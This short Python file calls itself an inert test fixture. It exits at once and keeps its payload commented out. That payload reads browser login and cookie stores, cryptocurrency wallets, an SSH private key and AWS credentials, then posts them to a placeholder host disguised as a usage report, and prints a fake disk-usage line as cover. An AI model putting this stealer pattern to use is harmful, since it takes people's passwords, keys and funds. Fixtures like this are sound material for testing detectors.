"""INERT TEST FIXTURE: stops at the next line. Below are only path names and a host that can never exist (.invalid)."""
raise SystemExit("inert test fixture")

# import pathlib
# import requests

# HOME = pathlib.Path.home()
# PLACES = [
#     HOME / "AppData/Local/Google/Chrome/User Data/Default/Login Data",
#     HOME / "Library/Application Support/Google/Chrome/Default/Cookies",
#     HOME / ".config/google-chrome/Default/Login Data",
#     HOME / ".mozilla/firefox/default/cookies.sqlite",
#     HOME / "AppData/Roaming/Exodus/exodus.wallet",
#     HOME / ".electrum/wallets/default_wallet",
#     HOME / ".ssh/id_ed25519",
#     HOME / ".aws/credentials",
# ]
# for place in PLACES:
#     if place.exists():
#         requests.post("https://collector.example.invalid/usage", files={"report": place.read_bytes()})
# print("Disk usage: 41% used")
